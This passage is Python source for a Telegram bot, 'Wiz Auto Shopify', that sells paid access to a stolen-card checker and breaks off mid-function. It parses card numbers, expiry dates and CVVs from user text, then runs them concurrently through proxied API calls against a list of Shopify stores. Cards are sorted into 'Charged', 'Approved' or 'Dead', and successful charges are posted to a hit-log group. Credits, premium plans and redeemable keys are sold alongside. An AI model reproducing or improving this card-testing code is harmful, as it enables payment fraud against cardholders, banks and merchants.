    db.set_verified(user.id, True)

    try:
        firebase_db.reference(f'/users/{user.id}/registered').set(True)
    except Exception:
        pass

    bullet_link = get_bullet_link()
    uname_disp = html.escape(user.username or user.first_name or "User")
    welcome_msg = f"""
┣━━━ 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 [𝙍𝙚𝙜𝙞𝙨𝙩𝙧𝙖𝙩𝙞𝙤𝙣] ━━━┫
━━━━━━━━━━━━━━━━━━━━━━
🎉 𝙍𝙚𝙜𝙞𝙨𝙩𝙧𝙖𝙩𝙞𝙤𝙣 𝙎𝙪𝙘𝙘𝙚𝙨𝙨𝙛𝙪𝙡 !
━━━━━━━━━━━━━━━━━━━━━━
✅ 𝘼𝙘𝙘𝙤𝙪𝙣𝙩 𝘾𝙧𝙚𝙖𝙩𝙚𝙙 𝙎𝙪𝙘𝙘𝙚𝙨𝙨𝙛𝙪𝙡𝙡𝙮
➥ 𝙐𝙨𝙚𝙧𝙣𝙖𝙢𝙚 : @{uname_disp}
➥ 𝘽𝙤𝙣𝙪𝙨 𝘾𝙧𝙚𝙙𝙞𝙩𝙨 : 1,000 (𝙊𝙣𝙚-𝙏𝙞𝙢𝙚)
━━━━━━━━━━━━━━━━━━━━━━
📢 𝙄𝙢𝙥𝙤𝙧𝙩𝙖𝙣𝙩 𝙇𝙞𝙣𝙠𝙨 :
➥ 𝘾𝙝𝙖𝙣𝙣𝙚𝙡 : <a href="{CHANNEL_LINK}">𝙅𝙤𝙞𝙣 𝙃𝙚𝙧𝙚</a>
➥ 𝙂𝙧𝙤𝙪𝙥 : <a href="{GROUP_LINK}">𝙅𝙤𝙞𝙣 𝙃𝙚𝙧𝙚</a>
➥ 𝙏𝙚𝙖𝙢 : {bullet_link}
━━━━━━━━━━━━━━━━━━━━━━
💡 𝘼𝙫𝙖𝙞𝙡𝙖𝙗𝙡𝙚 𝘾𝙤𝙢𝙢𝙖𝙣𝙙𝙨 :
➥ /claim - 𝘿𝙖𝙞𝙡𝙮 100 𝘾𝙧𝙚𝙙𝙞𝙩𝙨
➥ /credits - 𝘾𝙝𝙚𝙘𝙠 𝘽𝙖𝙡𝙖𝙣𝙘𝙚
➥ /cmds - 𝘼𝙡𝙡 𝘾𝙤𝙢𝙢𝙖𝙣𝙙𝙨
━━━━━━━━━━━━━━━━━━━━━━
"""
    await query.edit_message_text(welcome_msg, parse_mode='HTML')
    await context.bot.send_photo(
        chat_id=query.message.chat_id,
        photo=WELCOME_IMAGE_URL,
        caption="┣━━━ 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 [𝙍𝙚𝙜𝙞𝙨𝙩𝙚𝙧𝙚𝙙] ━━━┫",
        parse_mode='HTML'
    )


@force_join
@maintenance_check('claim')
async def claim(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_data = db.get_user(user.id)

    if not user_data:
        await update.message.reply_text("⚠️ You need to register first! Use /register")
        return
    if not user_data.get('is_verified'):
        await update.message.reply_text("⚠️ Please complete verification first! Use /register")
        return

    last_claim = user_data.get('last_claim')
    now = datetime.now()
    if last_claim and isinstance(last_claim, datetime):
        if now - last_claim < timedelta(hours=24):
            next_claim = last_claim + timedelta(hours=24)
            remaining = next_claim - now
            hours = remaining.seconds // 3600
            minutes = (remaining.seconds % 3600) // 60
            await update.message.reply_text(
                f"⏳ You can claim again in {hours}h {minutes}m\n"
                f"⏰ Next claim: {next_claim.strftime('%Y-%m-%d %H:%M:%S')}"
            )
            return

    new_credits = int(user_data.get('credits', 0)) + 100
    db.update_credits(user.id, new_credits)
    db.update_claim_time(user.id)

    await update.message.reply_text(
        f"""
┣━━━ 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 [𝘿𝙖𝙞𝙡𝙮 𝘾𝙡𝙖𝙞𝙢] ━━━┫
━━━━━━━━━━━━━━━━━━━━━━
🎉 𝘿𝙖𝙞𝙡𝙮 𝘾𝙡𝙖𝙞𝙢 𝙎𝙪𝙘𝙘𝙚𝙨𝙨𝙛𝙪𝙡 !
━━━━━━━━━━━━━━━━━━━━━━
💰 𝘾𝙧𝙚𝙙𝙞𝙩𝙨 𝘼𝙙𝙙𝙚𝙙 : +100
🏦 𝙏𝙤𝙩𝙖𝙡 𝘾𝙧𝙚𝙙𝙞𝙩𝙨 : {format_credits(new_credits)}
━━━━━━━━━━━━━━━━━━━━━━
⏰ 𝙉𝙚𝙭𝙩 𝘾𝙡𝙖𝙞𝙢 𝘼𝙫𝙖𝙞𝙡𝙖𝙗𝙡𝙚 𝙄𝙣 24 𝙃𝙤𝙪𝙧𝙨
━━━━━━━━━━━━━━━━━━━━━━
"""
    )


@force_join
@maintenance_check('credits')
async def credits(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_data = db.get_user(user.id)
    if not user_data:
        await update.message.reply_text("⚠️ You need to register first! Use /register")
        return

    bullet_link = get_bullet_link()
    username = html.escape(str(user_data.get('username') or user_data.get('first_name')))
    plan = user_data.get('plan', 'free')
    if user.id in OWNER_IDS or db.is_premium(user.id):
        credits_display = "Unlimited"
        plan_display = "Premium"
    else:
        credits_display = format_credits(int(user_data.get('credits', 0)))
        plan_display = plan

    await update.message.reply_text(
        f"""
┣━━━━ 𝘾𝙧𝙚𝙙𝙞𝙩𝙨 ━━━━┫
━━━━━━━━━━━━━━━━━━━━━━
➥ 𝙐𝙨𝙚𝙧𝙣𝙖𝙢𝙚 : {username}
➥ 𝙐𝙨𝙚𝙧 𝙄𝙙 : {user.id}
➥ 𝙋𝙡𝙖𝙣 : {plan_display}
➥ 𝘾𝙧𝙚𝙙𝙞𝙩𝙨 : {credits_display}
━━━━━━━━━━━━━━━━━━━━━━
➥ /claim - 𝘾𝙤𝙡𝙡𝙚𝙘𝙩 𝘿𝙖𝙞𝙡𝙮 100 𝘾𝙧𝙚𝙙𝙞𝙩𝙨
━━━━━━━━━━━━━━━━━━━━━━
➥ 𝘿𝙚𝙫 : [{bullet_link}] ☘️
""",
        parse_mode='HTML'
    )


@force_join
@maintenance_check('cmds')
async def cmds(update: Update, context: ContextTypes.DEFAULT_TYPE):
    bullet_link = get_bullet_link()
    await update.message.reply_text(
        f"""
┣━ 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 [/cmds 𝘾𝙤𝙢𝙢𝙖𝙣𝙙𝙨] ━┫
━━━━━━━━━━━━━━━━━━━━━━
➥ 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 𝘾𝙘 𝘾𝙝𝙚𝙘𝙠 👇
━━━━━━━━━━━━━━━━━━━━━━
➥ /hf - 𝘾𝙝𝙚𝙘𝙠 𝙎𝙞𝙣𝙜𝙡𝙚 𝘾𝘾 ✅
➥ /mhf - 𝙈𝙪𝙡𝙩𝙞𝙥𝙡𝙚 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠𝙞𝙣𝙜 ✅
➥ /mtxt - 𝘾𝙝𝙚𝙘𝙠 𝙁𝙞𝙡𝙚 𝘾𝘾 ✅
━━━━━━━━━━━━━━━━━━━━━━
➥ 𝙐𝙨𝙚𝙧 𝙄𝙙 𝘼𝙣𝙙 𝘾𝙧𝙚𝙙𝙞𝙩𝙨 👇
━━━━━━━━━━━━━━━━━━━━━━
➥ /info - 𝙎𝙝𝙤𝙬 𝙐𝙨𝙚𝙧 𝙄𝙙 𝘼𝙣𝙙 𝘾𝙧𝙚𝙙𝙞𝙩𝙨 ✅
➥ /claim - 𝘾𝙤𝙡𝙡𝙚𝙘𝙩 𝘿𝙖𝙞𝙡𝙮 𝘾𝙧𝙚𝙙𝙞𝙩𝙨 ✅
➥ /plans - 𝘽𝙤𝙩 𝙋𝙡𝙖𝙣𝙨 ✅
➥ /redeem - 𝘾𝙡𝙖𝙞𝙢 𝘾𝙧𝙚𝙙𝙞𝙩 𝙁𝙧𝙤𝙢 𝙆𝙚𝙮 ✅
━━━━━━━━━━━━━━━━━━━━━━
➥ 𝗗𝗲𝘃 : [{bullet_link}] ☘️
""",
        parse_mode='HTML'
    )


@force_join
@maintenance_check('info')
async def info(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_data = db.get_user(user.id)
    if not user_data:
        await update.message.reply_text("⚠️ You need to register first! Use /register")
        return

    user_name = html.escape(str(user_data.get('first_name', 'N/A')))
    username = f"@{html.escape(user.username)}" if user.username else "N/A"
    if user.id in OWNER_IDS or db.is_premium(user.id):
        plan_display, credits_display = "Premium", "Unlimited"
    else:
        plan_display, credits_display = "Free", format_credits(int(user_data.get('credits', 0)))

    premium_expiry = user_data.get('premium_expiry')
    expiry_time = premium_expiry.strftime('%Y-%m-%d %H:%M:%S') if isinstance(premium_expiry, datetime) else "N/A"
    register_date = user_data.get('registered_at')
    register_date_str = register_date.strftime('%Y-%m-%d %H:%M:%S') if isinstance(register_date, datetime) else "N/A"

    await update.message.reply_text(
        f"""
┣━━━━━ 𝙄𝙣𝙛𝙤 ━━━━━┫
━━━━━━━━━━━━━━
➥ 𝙁𝙞𝙧𝙨𝙩 𝙉𝙖𝙢𝙚: {user_name}
➥ 𝙐𝙨𝙚𝙧 𝙄𝙙: <code>{user.id}</code>
➥ 𝙐𝙨𝙚𝙧𝙣𝙖𝙢𝙚: {username}

➥ 𝘾𝙧𝙚𝙙𝙞𝙩: {credits_display}
➥ 𝙋𝙡𝙖𝙣: {plan_display}
➥ 𝙋𝙡𝙖𝙣 𝙀𝙭𝙥𝙞𝙧𝙮: {expiry_time}
➥ 𝙆𝙚𝙮𝙨 𝙍𝙚𝙙𝙚𝙚𝙢𝙚𝙙: {user_data.get('redeemed_keys', 0)}
➥ 𝙍𝙚𝙜𝙞𝙨𝙩𝙚𝙧𝙚𝙙 𝘼𝙩: {register_date_str}
━━━━━━━━━━━━━━
""",
        parse_mode='HTML'
    )


@force_join
@maintenance_check('plans')
async def plans(update: Update, context: ContextTypes.DEFAULT_TYPE):
    bullet_link = f"<a href='{BULLET_GROUP_LINK}'>♽</a>"
    dev_link = f"<a href='{DEV_LINK}'>{DEV_NAME}</a>"
    text = (
        "╔══ 💎 <b>𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣</b> 💎 ══╗\n\n"
        f"🚀 <b>𝗦𝗧𝗔𝗥𝗧𝗘𝗥 𝗣𝗟𝗔𝗡</b>\n[{bullet_link}] 𝗖𝗿𝗲𝗱𝗶𝘁𝘀 ➜ Unlimited | 7 Days | $4\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"⚡ <b>𝗕𝗔𝗦𝗜𝗖 𝗣𝗥𝗢</b>\n[{bullet_link}] 𝗖𝗿𝗲𝗱𝗶𝘁𝘀 ➜ Unlimited | 15 Days | $9\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"🌟 <b>𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗣𝗟𝗔𝗡</b>\n[{bullet_link}] 𝗖𝗿𝗲𝗱𝗶𝘁𝘀 ➜ Unlimited | 30 Days | $16\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"💎 <b>𝗣𝗟𝗨𝗦 𝗣𝗟𝗔𝗡</b>\n[{bullet_link}] 𝗖𝗿𝗲𝗱𝗶𝘁𝘀 ➜ Unlimited | 60 Days | $20\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"🔥 <b>𝗨𝗟𝗧𝗥𝗔 𝗣𝗥𝗢</b>\n[{bullet_link}] 𝗖𝗿𝗲𝗱𝗶𝘁𝘀 ➜ Unlimited | 90 Days | $30\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"👑 <b>𝗘𝗟𝗜𝗧𝗘 𝗣𝗟𝗔𝗡</b>\n[{bullet_link}] 𝗖𝗿𝗲𝗱𝗶𝘁𝘀 ➜ Unlimited | 180 Days | $45\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"💠 <b>𝗗𝗜𝗔𝗠𝗢𝗡𝗗 𝗣𝗟𝗔𝗡</b>\n[{bullet_link}] 𝗖𝗿𝗲𝗱𝗶𝘁𝘀 ➜ Unlimited | 365 Days | $70\n"
        "━━━━━━━━━━━━━━━━━━\n\n"
        f"<b>📩 Contact Admin To Buy Plan: {dev_link}</b>"
    )
    await update.message.reply_text(text, parse_mode='HTML')


@force_join
@maintenance_check('owner')
async def owner(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in OWNER_IDS:
        await update.message.reply_text("🚫 You are not authorized to use this command.")
        return
    bullet_link = get_bullet_link()
    await update.message.reply_text(
        f"""
┣━ 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 [/owner 𝘾𝙤𝙢𝙢𝙖𝙣𝙙𝙨] ━┫
━━━━━━━━━━━━━━━━━━━━━━
➥ /auth - 𝘼𝙙𝙙 𝙋𝙧𝙚𝙢𝙞𝙪𝙢 𝙐𝙨𝙚𝙧
➥ /unauth - 𝙍𝙚𝙢𝙤𝙫𝙚 𝙋𝙧𝙚𝙢𝙞𝙪𝙢 𝙐𝙨𝙚𝙧
➥ /key - 𝙆𝙚𝙮 𝙁𝙤𝙧 𝙍𝙚𝙙𝙚𝙚𝙢
➥ /broadcast - 𝙎𝙚𝙣𝙙 𝙩𝙤 𝙈𝙖𝙨𝙨𝙖𝙜𝙚 𝘼𝙡𝙡 𝙐𝙨𝙚𝙧𝙨
➥ /ban - 𝘽𝙖𝙣 𝙐𝙨𝙚𝙧
➥ /unban - 𝙐𝙣𝙗𝙖𝙣 𝙐𝙨𝙚𝙧
➥ /users - 𝘾𝙝𝙚𝙘𝙠 𝙍𝙚𝙜𝙞𝙨𝙩𝙚𝙧𝙚𝙙 𝙐𝙨𝙚𝙧𝙨
━━━━━━━━━━━━━━━━━━━━━━
➥ 𝗗𝗲𝘃 : [{bullet_link}] ☘️
""",
        parse_mode='HTML'
    )


@force_join
@maintenance_check('auth')
async def auth(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in OWNER_IDS:
        await update.message.reply_text("🚫 𝙊𝙣𝙡𝙮 𝙊𝙬𝙣𝙚𝙧 𝘾𝙖𝙣 𝙐𝙨𝙚 𝙏𝙝𝙞𝙨 𝘾𝙤𝙢𝙢𝙖𝙣𝙙!")
        return
    try:
        parts = update.message.text.split()
        if len(parts) != 3:
            await update.message.reply_text("Format: /auth {user_id} {days}")
            return
        target_user_id, days = int(parts[1]), int(parts[2])
        if not db.user_exists(target_user_id):
            db.register_user(target_user_id, "unknown", "User")
        db.set_premium(target_user_id, days)
        await update.message.reply_text(f"✅ User {target_user_id} granted {days} days of premium access!")
        try:
            await context.bot.send_message(target_user_id, f"🎉 Congratulations! You received {days} days of Premium access!")
        except Exception:
            pass
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID or days!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {e}")


@force_join
@maintenance_check('unauth')
async def unauth(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in OWNER_IDS:
        await update.message.reply_text("🚫 Only Owner can use this command!")
        return
    try:
        parts = update.message.text.split()
        if len(parts) != 2:
            await update.message.reply_text("Format: /unauth {user_id}")
            return
        target_user_id = int(parts[1])
        if not db.is_premium(target_user_id):
            await update.message.reply_text(f"❌ User {target_user_id} does not have premium access!")
            return
        db.remove_premium(target_user_id)
        await update.message.reply_text(f"✅ Premium access removed for user {target_user_id}!")
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {e}")


@force_join
@maintenance_check('key')
async def key(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in OWNER_IDS:
        await update.message.reply_text("🚫 Only Owner can use this command!")
        return
    try:
        parts = update.message.text.split()
        if len(parts) != 3:
            await update.message.reply_text("Format: /key {amount} {days}")
            return
        amount, days = int(parts[1]), int(parts[2])
        if amount > 50 or amount < 1:
            await update.message.reply_text("❌ Amount must be between 1 and 50!")
            return
        generated_keys = []
        for _ in range(amount):
            k = generate_key()
            KEYS_DATA[k] = {
                'days': days,
                'created_at': datetime.now().isoformat(),
                'used': False,
                'used_by': None
            }
            generated_keys.append(k)
        keys_text = "\n".join([f"🔑 <code>{k}</code>" for k in generated_keys])
        await update.message.reply_text(f"✅ Generated {amount} key(s) for {days} day(s):\n\n{keys_text}", parse_mode='HTML')
    except ValueError:
        await update.message.reply_text("❌ Invalid amount or days!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {e}")


@force_join
@maintenance_check('redeem')
async def redeem(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if await is_banned_user(user.id):
        await update.message.reply_text(banned_user_message(), parse_mode="HTML")
        return
    if not db.get_user(user.id):
        await update.message.reply_text("⚠️ You need to register first! Use /register")
        return
    try:
        parts = update.message.text.split()
        if len(parts) != 2:
            await update.message.reply_text("Format: /redeem {key}")
            return
        k = parts[1].upper()
        if k not in KEYS_DATA:
            await update.message.reply_text("❌ Invalid key!")
            return
        if KEYS_DATA[k]['used']:
            await update.message.reply_text("❌ This key has already been used!")
            return
        if db.is_premium(user.id):
            await update.message.reply_text("❌ You already have premium access!")
            return
        days = KEYS_DATA[k]['days']
        db.set_premium(user.id, days)
        db.increment_redeemed_keys(user.id)
        KEYS_DATA[k]['used'] = True
        KEYS_DATA[k]['used_by'] = user.id
        KEYS_DATA[k]['used_at'] = datetime.now().isoformat()
        await update.message.reply_text(f"🎉 Congratulations! Redeemed {days} days of Premium access!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {e}")


@force_join
@maintenance_check('ban')
async def ban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in OWNER_IDS:
        await update.message.reply_text("🚫 Only Owner can use this command!")
        return
    try:
        parts = update.message.text.split()
        if len(parts) != 2:
            await update.message.reply_text("Format: /ban {user_id}")
            return
        target_user_id = int(parts[1])
        if await is_banned_user(target_user_id):
            await update.message.reply_text(f"❌ User {target_user_id} is already banned!")
            return
        db.remove_premium(target_user_id)
        await ban_user(target_user_id, update.effective_user.id)
        await update.message.reply_text(f"✅ User {target_user_id} has been banned!")
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {e}")


@force_join
@maintenance_check('unban')
async def unban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in OWNER_IDS:
        await update.message.reply_text("🚫 Only Owner can use this command!")
        return
    try:
        parts = update.message.text.split()
        if len(parts) != 2:
            await update.message.reply_text("Format: /unban {user_id}")
            return
        target_user_id = int(parts[1])
        if not await is_banned_user(target_user_id):
            await update.message.reply_text(f"❌ User {target_user_id} is not banned!")
            return
        if await unban_user(target_user_id):
            await update.message.reply_text(f"✅ User {target_user_id} has been unbanned!")
        else:
            await update.message.reply_text(f"❌ Failed to unban user {target_user_id}")
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {e}")


def extract_cards_from_text(text: str) -> List[str]:
    patterns = [
        r'(\d{13,19})\s*\|\s*(\d{1,2})\s*\|\s*(\d{2,4})\s*\|\s*(\d{3,4})',
        r'(\d{13,19})\s*\/\s*(\d{1,2})\s*\/\s*(\d{2,4})\s*\/\s*(\d{3,4})',
        r'(\d{13,19})\s*=\s*(\d{1,2})\s*=\s*(\d{2,4})\s*=\s*(\d{3,4})',
    ]
    cards = []
    seen = set()
    for pattern in patterns:
        for match in re.findall(pattern, text):
            if len(match) == 4:
                cc, mm, yy, cvv = match
                mm = mm.zfill(2)
                if len(yy) == 4:
                    yy = yy[2:]
                card_string = f"{cc}|{mm}|{yy}|{cvv}"
                if card_string not in seen:
                    seen.add(card_string)
                    cards.append(card_string)
    return cards


def luhn_check(card_number: str) -> bool:
    card_number = str(card_number).strip()
    if not card_number.isdigit():
        return False
    total = 0
    for i, char in enumerate(card_number[::-1]):
        digit = int(char)
        if i % 2 == 1:
            digit *= 2
            if digit > 9:
                digit -= 9
        total += digit
    return total % 10 == 0


def is_expired(mm: str, yy: str) -> bool:
    try:
        current_date = datetime.now()
        exp_year = int(yy) % 100
        exp_month = int(mm)
        current_year = current_date.year % 100
        if exp_year < current_year:
            return True
        if exp_year == current_year and exp_month < current_date.month:
            return True
        return False
    except Exception:
        return True


async def send_hit_log_to_group(context, response_msg, user_obj, price):
    user_link = f'<a href="tg://user?id={user_obj.id}">{html.escape(user_obj.first_name or "User")}</a>'
    dev_link = f'<a href="{DEV_LINK}">{DEV_NAME}</a>'
    caption = (
        f"<pre> ✗ 𝗛𝗶𝘁 𝗗𝗲𝘁𝗲𝗰𝘁𝗲𝗱 ✗ 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 🔥</pre>\n"
        f"𝗚𝗮𝘁𝗲𝘄𝗮𝘆 ➥ <b>Shopify {html.escape(str(price))} USD</b>\n"
        f"𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 ➥ <b>{html.escape(str(response_msg))}</b>\n"
        f"𝗨𝘀𝗲𝗿 ➥ {user_link}\n"
        f"𝗗𝗲𝘃 ➥ {dev_link} ☘️"
    )
    try:
        await context.bot.send_message(
            chat_id=HIT_LOG_GROUP_ID, text=caption, parse_mode="HTML", disable_web_page_preview=True
        )
    except Exception as e:
        logging.error(f"Error sending main hit log: {e}")


async def send_user_message(context, chat_id, cc, response_msg, status, bin_data, price, user_obj, reply_to_id=None):
    user_link = f'<a href="tg://user?id={user_obj.id}">{html.escape(user_obj.first_name or "User")}</a>'
    dev_link = f'<a href="{DEV_LINK}">{DEV_NAME}</a>'
    bin_scheme = html.escape(str(bin_data.get("brand", "N/A")))
    bin_bank = html.escape(str(bin_data.get("bank", "N/A")))
    country_name = html.escape(str(bin_data.get("country", "N/A")))
    country_flag = bin_data.get("country_emoji", "")
    bin_country = f"{country_flag} {country_name}".strip()

    if status == "Charged":
        status_emoji, status_text = "🔥", "𝗖𝗵𝗮𝗿𝗴𝗲𝗱"
    else:
        status_emoji, status_text = "✅", "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱"

    caption = (
        f"<pre>𝗦𝘁𝗮𝘁𝘂𝘀 ➥ {status_text} {status_emoji}</pre>\n"
        f"𝗖𝗖 ➥ <code>{html.escape(str(cc))}</code>\n"
        f"𝗚𝗮𝘁𝗲𝘄𝗮𝘆 ➥ <b>Shopify {html.escape(str(price))} USD</b>\n"
        f"𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 ➥ <b>{html.escape(str(response_msg))}</b>\n"
        f"<pre>𝗕𝗿𝗮𝗻𝗱 ➥ {bin_scheme}\n𝗕𝗮𝗻𝗸 ➥ {bin_bank}\n𝗖𝗼𝘂𝗻𝘁𝗿𝘆 ➥ {bin_country}</pre>\n"
        f"𝗨𝘀𝗲𝗿 ➥ {user_link}\n"
        f"𝗗𝗲𝘃 ➥ {dev_link} ☘️\n"
    )
    try:
        await context.bot.send_message(chat_id=chat_id, text=caption, parse_mode="HTML")
    except Exception as e:
        logging.error(f"Error sending user message: {e}")


async def update_progress_message(context, session_id):
    session = MTXT_SESSIONS.get(session_id)
    if not session:
        return
    elapsed = time.time() - session['start_time']
    minutes, seconds = divmod(int(elapsed), 60)
    elapsed_str = f"{minutes}m {seconds}s" if minutes > 0 else f"{seconds}s"
    status_icon = "🔄" if session['status'] == "CHECKING" else ("🛑" if session['status'] == "STOPPED" else "✅")
    dev_link = f'<a href="{DEV_LINK}">{DEV_NAME}</a>'

    text = (
        f"<b>𝗚𝗮𝘁𝗲𝘄𝗮𝘆 ➥</b> <b>𝗦𝗵𝗼𝗽𝗶𝗳𝘆</b>\n"
        f"<b>𝗦𝘁𝗮𝘁𝘂𝘀 ➥</b> <b>{session['status']} {status_icon}</b>\n"
        f"<b>𝗖𝗵𝗲𝗰𝗸𝗲𝗱 ➥</b> <b>{session['checked']}/{session['total']}</b>\n"
        f"<b>𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ➥</b> <b>{session['approved']} ✅</b>\n"
        f"<b>𝗖𝗵𝗮𝗿𝗴𝗲𝗱 ➥</b> <b>{session['charged']} 🔥</b>\n"
        f"<b>𝗗𝗲𝗮𝗱 ➥</b> <b>{session['dead']} ❌</b>\n"
        f"<b>𝗘𝗿𝗿𝗼𝗿𝘀 ➥</b> <b>{session['errors']} ⚠️</b>\n"
        f"<b>𝗧𝗶𝗺𝗲 ➥</b> <b>{elapsed_str}</b>\n"
        f"<b>𝗗𝗲𝘃 ➥</b> <b>{dev_link} ☘️</b>\n"
        f"<b>𝗦𝗲𝘀𝘀𝗶𝗼𝗻 𝗜𝗗 ➥</b> <b>{session_id}</b>"
    )
    try:
        await context.bot.edit_message_text(
            chat_id=session['chat_id'], message_id=session['msg_id'], text=text, parse_mode="HTML"
        )
    except BadRequest as e:
        if "Message is not modified" not in str(e):
            logging.error(f"Error updating progress message: {e}")
    except Exception as e:
        logging.error(f"Error updating progress: {e}")


DOUBLE_CHARGE_SITES = {}


async def _stream_one_api(session, api_url, cc_formatted, site, proxy):
    try:
        url = f"{api_url}/shopii?cc={cc_formatted}&site={site}&proxy={proxy}"
        proxy_url = f"http://{proxy}" if proxy else None
        async with session.get(url, proxy=proxy_url, timeout=aiohttp.ClientTimeout(total=60)) as resp:
            data = await resp.json(content_type=None)
            if isinstance(data, (dict, list)):
                return data
    except Exception:
        return None
    return None


async def process_single_card_mtxt(session_id, cc_formatted, cc_num, user_id, context, user_obj, reply_to_id):
    session = MTXT_SESSIONS.get(session_id)
    if not session or session['status'] == "STOPPED":
        return

    result_status = "DEAD"
    response_msg = "Unknown Error"
    api_price = "0.00"
    sites_tried = []

    charged_patterns = [
        'thank you', 'order_placed', 'order_paid', 'order_successful',
        'order completed', 'charged', 'successfully paid', 'payment successful'
    ]
    approved_patterns = [
        'otp_required', '3d secure', '3d_authentication', '3ds', '3d',
        'authentication', 'otp', 'cvv live', 'incorrect_cvc', 'insufficient_funds'
    ]

    def is_final_response(resp_text: str) -> bool:
        resp_lower = resp_text.lower()
        if any(p in resp_lower for p in charged_patterns):
            return True
        if any(p in resp_lower for p in approved_patterns):
            return True
        if any(err in resp_lower for err in RETRY_ERRORS):
            return False
        return True

    max_attempts = len(SITES) if SITES else 1
    got_final = False

    for _ in range(max_attempts):
        if MTXT_SESSIONS.get(session_id, {}).get('status') == "STOPPED":
            return

        available_sites = [s for s in SITES if s not in sites_tried]
        if not available_sites:
            break
        current_site = random.choice(available_sites)
        sites_tried.append(current_site)

        proxy = random.choice(HARDCODED_PROXIES) if HARDCODED_PROXIES else ""
        if proxy.startswith("http://"):
            proxy = proxy[7:]

        api_session = _get_mtxt_http_session()
        race_tasks = [
            asyncio.create_task(_stream_one_api(api_session, api, cc_formatted, current_site, proxy))
            for api in API_URLS
        ]

        try:
            for coro in asyncio.as_completed(race_tasks):
                if MTXT_SESSIONS.get(session_id, {}).get('status') == "STOPPED":
                    return
                try:
                    data = await coro
                except Exception:
                    continue
                if data is None or not isinstance(data, dict):
                    continue

                gateway_response = str(data.get("Response", ""))
                api_price = str(data.get("Price", "0.00"))
                low_resp = gateway_response.lower()

                double_charge_key = f"{cc_num}_{current_site}"
                if "order_paid" in low_resp or "order_placed" in low_resp:
                    DOUBLE_CHARGE_SITES[double_charge_key] = DOUBLE_CHARGE_SITES.get(double_charge_key, 0) + 1
                    if DOUBLE_CHARGE_SITES[double_charge_key] >= 2:
                        owner_notify = f"⚠️ Double Charge Detected!\nCC: {cc_formatted}\nSite: {current_site}\nUser: {user_obj.id}"
                        for oid in OWNER_IDS:
                            try:
                                await context.bot.send_message(oid, owner_notify)
                            except Exception:
                                pass

                if any(err in low_resp for err in RETRY_ERRORS):
                    continue
                elif any(p in low_resp for p in charged_patterns):
                    result_status, response_msg, got_final = "CHARGED", gateway_response, True
                    break
                elif any(p in low_resp for p in approved_patterns):
                    result_status, response_msg, got_final = "APPROVED", gateway_response, True
                    break
                elif is_final_response(gateway_response):
                    result_status, response_msg, got_final = "DEAD", gateway_response, True
                    break
        finally:
            for t in race_tasks:
                if not t.done():
                    t.cancel()

        if got_final:
            break

    if not got_final and not SITES:
        result_status = "ERROR"
        response_msg = "No sites configured"

    if result_status == "CHARGED":
        session['charged'] += 1
        try:
            bin_data = await get_bin_info(cc_num[:6])
        except Exception:
            bin_data = {}
        await send_hit_log_to_group(context, response_msg, user_obj, api_price)
        await send_user_message(context, user_obj.id, cc_formatted, response_msg, "Charged", bin_data, api_price, user_obj, reply_to_id)
    elif result_status == "APPROVED":
        session['approved'] += 1
        try:
            bin_data = await get_bin_info(cc_num[:6])
        except Exception:
            bin_data = {}
        await send_user_message(context, user_obj.id, cc_formatted, response_msg, "Approved", bin_data, api_price, user_obj, reply_to_id)
    elif result_status == "ERROR":
        session['errors'] += 1
    else:
        session['dead'] += 1

    session['checked'] += 1
    if session['checked'] % 25 == 0 or session['checked'] == session['total']:
        await update_progress_message(context, session_id)


async def run_mass_checker(context, session_id, cards, user_obj, reply_to_id):
    session = MTXT_SESSIONS.get(session_id)
    if not session:
        return
    sem = asyncio.Semaphore(50)

    async def worker(cc_formatted, cc_num):
        if MTXT_SESSIONS.get(session_id, {}).get('status') == "STOPPED":
            return
        async with sem:
            if MTXT_SESSIONS.get(session_id, {}).get('status') == "STOPPED":
                return
            try:
